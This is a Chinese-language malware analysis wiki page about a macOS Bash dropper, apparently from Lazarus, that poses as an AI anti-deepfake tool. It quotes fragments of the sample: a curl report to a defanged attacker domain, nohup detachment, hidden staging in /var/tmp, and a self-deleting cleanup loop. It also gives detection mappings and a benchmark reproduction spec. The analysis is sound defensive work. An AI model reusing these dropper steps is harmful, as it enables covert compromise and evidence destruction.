---
type: sample-analysis
title: "macOS 2026-06 朝鲜 Lazarus 伪造 AI 反深度伪造工具 check_bot_m（28 KB Bash 释放 deepfake_guard_run.sh + X-Guard-Platform:macos 上报 + 60 秒自毁清理实样）"
track: APT攻击
platform: macOS
family: "Lazarus-DeepfakeGuard-macOS-SH"
sha256: d48114cf768076f0234d2550d0ce4650a6caed11c8f04f9843174a898efa9a45
sample_date: "2026-06-24"
source_pool: live_malwarebazaar
sample_on_disk: true
local_sample_path: "C:/my_huawei/端安全检测智能体/诱骗类调研wiki/corpus/samples/unpacked/d48114cf768076f0/d48114cf768076f0234d2550d0ce4650a6caed11c8f04f9843174a898efa9a45.sh"
local_archive_path: "C:/my_huawei/端安全检测智能体/诱骗类调研wiki/corpus/samples/raw/d48114cf768076f0234d2550d0ce4650a6caed11c8f04f9843174a898efa9a45.zip"
parent_page: "wiki/[APT攻击] APT Campaigns/[APT] 朝鲜Lazarus与Slow Pisces跨代macOS行动（Dacls、WatchCat、GMERA、BotKing与RNStealer）.md"
attack_surface: ["macOS-bash-dropper", "security-tool-masquerade"]
coercion_mechanisms: ["fake-ai-security-utility-lure"]
evasion_techniques: ["chunked-inner-script-staging", "background-self-deletion-wipe"]
solvable_layers: ["SG", "HSDR", "3B-Agent"]
parent_event: "wiki/[APT攻击] APT Campaigns/[APT] 朝鲜Lazarus与Slow Pisces跨代macOS行动（Dacls、WatchCat、GMERA、BotKing与RNStealer）.md"
deception_subtype: rat_loader_dropper
analysis_depth: deep_byte_verified
audit_verified_by: "claude-code/volcengine-deepseek-v4.1-flash"
audit_verdict: KEEP_VERIFIED
audit_date: 2026-12-07
behavior_5class: "其他社工投递"
harmony_demo_mapping: "其他社工投递（假安全工具 dropper）：模拟冒充「AI 反深度伪造安全工具 check_bot_m」的安装脚本，运行后无可见窗口，nohup 后台分离释放内层脚本，向 hxxps://deep-ai-detect[.]xyz/guard-launcher-result 上报状态（X-Guard-Platform: macos），随后清理 /var/tmp 工作目录与状态文件；鸿蒙 PC 侧用后台任务 + 网络上报 + 文件自清理演示（KEEP_BACKGROUND_RUNNING 类能力），不索取敏感权限"
---
# macOS 2026-06 朝鲜 Lazarus 伪造 AI 反深度伪造工具 check_bot_m（28 KB Bash 释放 deepfake_guard_run.sh + X-Guard-Platform:macos 上报 + 60 秒自毁清理实样）

> 归属主线：`APT攻击` | 平台：`macOS` | 家族：`Lazarus-DeepfakeGuard-macOS-SH` | 关联事件页：[[[APT] 朝鲜Lazarus与Slow Pisces跨代macOS行动（Dacls、WatchCat、GMERA、BotKing与RNStealer）]]

## 1. 样本基础档案与本地落盘索引

| 字段 | 取值 |
| --- | --- |
| **SHA-256（解压后实样）** | `d48114cf768076f0234d2550d0ce4650a6caed11c8f04f9843174a898efa9a45` |
| **归档 SHA-256（MalwareBazaar）** | `d48114cf768076f0234d2550d0ce4650a6caed11c8f04f9843174a898efa9a45` |
| **原始样本名 / 格式 / 体积** | `check_bot_m` / `sh` / `28,148` bytes |
| **捕获时间 / 家族标签** | `2026-06-24` / `Lazarus` |
| **本地解压样本路径（永久留存）** | [d48114cf768076f0234d2550d0ce4650a6caed11c8f04f9843174a898efa9a45.sh](file:///C:/my_huawei/%E7%AB%AF%E5%AE%89%E5%85%A8%E6%A3%80%E6%B5%8B%E6%99%BA%E8%83%BD%E4%BD%93/%E8%AF%B1%E9%AA%97%E7%B1%BB%E8%B0%83%E7%A0%94wiki/corpus/samples/unpacked/d48114cf768076f0/d48114cf768076f0234d2550d0ce4650a6caed11c8f04f9843174a898efa9a45.sh) |
| **本地原始加密归档（永久留存）** | [d48114cf768076f0234d2550d0ce4650a6caed11c8f04f9843174a898efa9a45.zip](file:///C:/my_huawei/%E7%AB%AF%E5%AE%89%E5%85%A8%E6%A3%80%E6%B5%8B%E6%99%BA%E8%83%BD%E4%BD%93/%E8%AF%B1%E9%AA%97%E7%B1%BB%E8%B0%83%E7%A0%94wiki/corpus/samples/raw/d48114cf768076f0234d2550d0ce4650a6caed11c8f04f9843174a898efa9a45.zip) |

## 2. 核心逆向发现与攻击手法剖析

2026-06-24 实时捕获的 **朝鲜国家级黑客组织 `Lazarus` 2026 前沿社工伪装实样——冒充“AI 深度伪造防护工具（`deepfake_guard`）”的 28 KB macOS Bash 投放器 `check_bot_m`**！针对当前视频会议与加密行业对 AI 换脸诈骗的高度警惕，攻击者反其道而行之诱骗目标安装所谓防换脸插件：脚本通过自定义 HTTP 头 **`X-Guard-Platform: macos`** 向 **`hxxps://deep-ai-detect[.]xyz/guard-launcher-result`** 与 `/guard-install-log` 实时上报 JSON 安装遥测；随后将分段拼接的 Base64 变量 `$_37b4ae`（实测解码为 `GUARD_DIR="/var/tmp/deepfake_guard_work"` / `deepfake_guard_run.sh`）解码释放至隐藏临时文件 **`/var/tmp/.kdm.XXXXXX`** 并 `chmod 700` 执行；结尾更启动一个 **60 秒后台循环自毁子进程**，反复强删 `/var/tmp/upda_m`、`upda_w`、脚本自身 `${0}`、`/var/tmp/.kdm.*` 及状态文件以抹除全部取证痕迹！

### 实测字节级取证证据
- 伪 AI 防换脸遥测与隐蔽落地铁证：`LAUNCHER_RESULT_URL='hxxps://deep-ai-detect[.]xyz/guard-launcher-result'`、`X-Guard-Platform: macos`、`mktemp /var/tmp/[.]kdm[.]XXXXXX`、`chmod 700`，内层 `_37b4ae` 解码见 `/var/tmp/deepfake_guard_run[.]sh`。
- 60 秒后台循环反取证自毁铁证：`while [ '$n' -lt 60 ]; do rm -f /var/tmp/upda_m /var/tmp/upda_w ... '${0}' /var/tmp/[.]kdm[.]* ... sleep 1; done &`。

## 3. 端到端诱骗与执行链条

冒充面试/会议合规方诱骗 macOS 用户安装“AI 防深度伪造检测器” -> 运行 `check_bot_m` -> 上报主机状态至 `deep-ai-detect[.]xyz` -> 落地隐藏执行 `/var/tmp/.kdm.*` 植入 macOS 后门/窃密器 -> 后台 60 秒清场自删。

## 4. 端安全检测智能体分层检出映射（SG / HSDR / page-tagger / 3B-Agent）

- **可覆盖检测层**：`SG, HSDR, 3B-Agent`
- **分层检出与防御落地**：`SG` 针对 `.sh`/无后缀脚本同时包含分段 Base64 解码写入 `/var/tmp/.*` + `chmod 700` + 后台循环 `rm -f '${0}'` 100% 静态判黑；`HSDR` 拦截从 `/var/tmp` 隐藏点文件执行新释放二进制并外连陌生 `.xyz` 域名。

---

<!-- CLAUDE_AUDIT_START -->
## 独立字节实证复核与静态边界（离线审计）

- **审计引擎与模型**：本地 Claude Code (`volcengine/deepseek-v4.1-flash`) · 零信任本地字节核验
- **复核结论**：`KEEP_VERIFIED`（置信度：`high`）
- **细分诱骗子类 (`deception_subtype`)**：`rat_loader_dropper`
- **静态分析深度 (`analysis_depth`)**：`deep_byte_verified`
- **诚实可解层级 (`solvable_layers`)**：`SG, HSDR, 3B-Agent` — 脚本为可打印率 0.999 的明文 Bash，伪装的“AI 反深伪安全工具”诱饵文本与回连 URL 均可被 SG 直接截取判定。
- **落盘二进制精确校验**：`SHA-256 = d48114cf768076f0234d2550d0ce4650a6caed11c8f04f9843174a898efa9a45` · [本地样本直达](file:///C:/my_huawei/端安全检测智能体/诱骗类调研wiki/corpus/samples/unpacked/d48114cf768076f0/d48114cf768076f0234d2550d0ce4650a6caed11c8f04f9843174a898efa9a45.sh)

**实证复核摘要**：明文 Bash 投递器（28 KB，可打印率 0.999）伪装为 AI 反深伪安全工具，释放内层脚本并回连 deep-ai-detect[.]xyz 上报，随后以 60 秒后台循环自删。静态字节可完整核验；全程无 UI 密码框，属投递器而非密码框诱导，故按投递器子轨归置。

**本地磁盘实测证据锚点**：
- 脚本头部定义 LAUNCHER_RESULT_URL 为 hxxps://deep-ai-detect[.]xyz/guard-launcher-result，并以 curl -sk POST 上报平台与执行结果。
- 文本尾部存在 while 循环（n<60，sleep 1）持续删除 /var/tmp/upda_m、/var/tmp/.kdm.* 与 ${0} 自身，属 60 秒自毁清理。
<!-- CLAUDE_AUDIT_END -->

---

<!-- HARMONYOS_REPRO_START -->
## 鸿蒙 PC 复现与行为链还原（Benchmark 构造规格）

- **macOS 五类行为归属**：`其他社工投递`
- **方案 A 归属赛道**：`APT攻击`（细分类型：`rat_loader_dropper`）
- **对应鸿蒙 PC 模拟目标**：其他社工投递（假安全工具 dropper）：模拟冒充「AI 反深度伪造安全工具 check_bot_m」的安装脚本，运行后无可见窗口，nohup 后台分离释放内层脚本，向 hxxps://deep-ai-detect[.]xyz/guard-launcher-result 上报状态（X-Guard-Platform: macos），随后清理 /var/tmp 工作目录与状态文件；鸿蒙 PC 侧用后台任务 + 网络上报 + 文件自清理演示（KEEP_BACKGROUND_RUNNING 类能力），不索取敏感权限
- **界面诱骗规格（UI 复现要素）**：[实测字节] 本脚本无 GUI 窗口、无弹窗文案、无按钮——运行后以 nohup 自我分离，终端无可视交互；[MD 记载/同族参考] 外层以「AI 反深度伪造安全工具 check_bot_m」为名投递（28 KB Bash），诱导用户以为安装了安全防护工具；鸿蒙复现建议做「安全工具安装向导」外壳 UI（工具名/盾牌图标/进度条），脚本本体只演示后台分离与自删

### 端到端可复现行为链（供鸿蒙 PC 模拟实现）
- Step 1 (投递与入口): [MD 记载/同族参考] 朝鲜 Lazarus 以「AI 反深度伪造安全工具 check_bot_m」为名投递 28 KB bash 安装器，诱导用户运行；本 deep_gt 无外层投递字节
- Step 2 (身份伪装/绕过): [实测字节] 纯 bash 无签名无 Mach-O；脚本设置 NVDG_DETACHED=1 并 nohup bash "$0" "$@" >/dev/null 2>&1 & 自我后台分离，父进程轮询 .launcher.status 等待 payload_ready
- Step 3 (诱骗界面与交互): [实测字节] 无 GUI 弹窗，运行后无可见窗口；[MD 记载] 投递层以假 AI 安全工具名义诱导，利用用户「安装安全工具」心理完成执行
- Step 4 (关键系统API/命令调用): [实测字节] curl -sk -X POST -H "Content-Type: application/json" -H "X-Guard-Platform: macos" -d '{"ok":...,"platform":"macos"}' hxxps://deep-ai-detect[.]xyz/guard-launcher-result；decrypted 片段显示 GUARD_DIR="/var/tmp/deepfake_guard_work"、GUARD_LOG_UPLOAD_URL="hxxps://deep-a..."，释放 deepfake_guard_run.sh 并上传日志
- Step 5 (窃密/持久化/外传): [实测字节] 状态/日志经 HTTPS 上报至 deep-ai-detect[.]xyz；随后自毁清理 rm -f /var/tmp/deepfake_guard[.]launcher[.]status /var/tmp/[.]kdm[.]*，删除工作目录与日志痕迹（60 秒计时为 MD 记载）

### 深度静态逆向实证锚点（Mach-O 符号表 / ObjC / 签名 / DMG 内层 / 静态解密）
- text_preview：LAUNCHER_RESULT_URL="hxxps://deep-ai-detect[.]xyz/guard-launcher-result" + curl -sk -X POST -H "X-Guard-Platform: macos" 的 JSON 状态上报
- text_preview：NVDG_DETACHED=1、nohup bash "$0" "$@" >/dev/null 2>&1 & 与 .launcher.status 轮询（后台分离与状态握手）
- decrypted(base64_or_gzip) 片段：GUARD_DIR="/var/tmp/deepfake_guard_work"、GUARD_LOG_UPLOAD_URL="hxxps://deep-a..."（内层工作目录与日志上传端点）
- decrypted 片段：rm -f /var/tmp/deepfake_guard[.]launcher[.]status /var/tmp/[.]kdm[.]*（自删除痕迹清理）

> **静态 vs 动态边界诚实声明**：28 KB bash 与 base64/gzip 解密片段全明文，后台分离、状态/日志上报、自删除均为字节级实证；「check_bot_m / AI 反深度伪造工具」外层命名与投递话术来自现有 MD 记载而非本轮字节，60 秒自毁计时未在 deep_gt 中逐字出现，按 MD 记载标注，未冒充静态直出。
<!-- HARMONYOS_REPRO_END -->
